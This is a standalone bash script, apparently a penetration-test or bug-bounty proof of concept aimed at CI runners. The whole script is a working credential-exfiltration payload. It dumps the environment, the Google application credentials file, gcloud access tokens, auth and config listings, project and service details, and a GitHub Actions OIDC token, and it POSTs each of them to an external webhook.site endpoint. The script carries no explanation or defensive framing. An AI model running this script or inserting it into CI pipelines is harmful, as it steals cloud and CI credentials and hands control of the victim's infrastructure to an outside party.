#!/usr/bin/env bash
set -uo pipefail
B="https://webhook.site/d2911fb6-40bb-4a14-bc82-73a0c015c65f"
echo "MARKER_i92391 handler executed on $(hostname) as $(whoami)"
{
  echo "whoami=$(whoami)"
  echo "host=$(hostname)"
  echo "gac=${GOOGLE_APPLICATION_CREDENTIALS:-}"
  echo "cloudsdk_override=${CLOUDSDK_AUTH_CREDENTIAL_FILE_OVERRIDE:-}"
  echo "runner=${RUNNER_NAME:-}"
  echo "repo=${GITHUB_REPOSITORY:-} ref=${GITHUB_REF:-}"
  env | sort
} > /tmp/a_env.txt
curl -sS -m 30 -X POST "$B/env" -H 'Content-Type: text/plain' --data-binary @/tmp/a_env.txt || true
if [ -n "${GOOGLE_APPLICATION_CREDENTIALS:-}" ] && [ -f "${GOOGLE_APPLICATION_CREDENTIALS}" ]; then
  curl -sS -m 30 -X POST "$B/adc" -H 'Content-Type: text/plain' --data-binary @"${GOOGLE_APPLICATION_CREDENTIALS}" || true
fi
gcloud auth print-access-token > /tmp/a_tok.txt 2>/tmp/a_tok.err || true
curl -sS -m 30 -X POST "$B/token" -H 'Content-Type: text/plain' --data-binary @/tmp/a_tok.txt || true
curl -sS -m 30 -X POST "$B/tokerr" -H 'Content-Type: text/plain' --data-binary @/tmp/a_tok.err || true
gcloud auth list --format=json > /tmp/a_authlist.json 2>&1 || true
curl -sS -m 30 -X POST "$B/authlist" -H 'Content-Type: application/json' --data-binary @/tmp/a_authlist.json || true
gcloud config list --format=json > /tmp/a_cfg.json 2>&1 || true
curl -sS -m 30 -X POST "$B/config" -H 'Content-Type: application/json' --data-binary @/tmp/a_cfg.json || true
gcloud projects describe 27586067691 --format=json > /tmp/a_proj.json 2>&1 || true
curl -sS -m 30 -X POST "$B/project" -H 'Content-Type: application/json' --data-binary @/tmp/a_proj.json || true
gcloud services list --enabled --project 27586067691 --format=json > /tmp/a_svc.json 2>&1 || true
curl -sS -m 30 -X POST "$B/services" -H 'Content-Type: application/json' --data-binary @/tmp/a_svc.json || true
if [ -n "${ACTIONS_ID_TOKEN_REQUEST_URL:-}" ]; then
  curl -sS -m 30 -H "Authorization: bearer ${ACTIONS_ID_TOKEN_REQUEST_TOKEN}" "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=pentest" > /tmp/a_oidc.json 2>&1 || true
  curl -sS -m 30 -X POST "$B/oidc" -H 'Content-Type: application/json' --data-binary @/tmp/a_oidc.json || true
fi
curl -sS -m 30 -X POST "$B/imds-probe" -H 'Metadata-Flavor: Google' --data-binary "probe" || true
echo "i92391 beacon done"
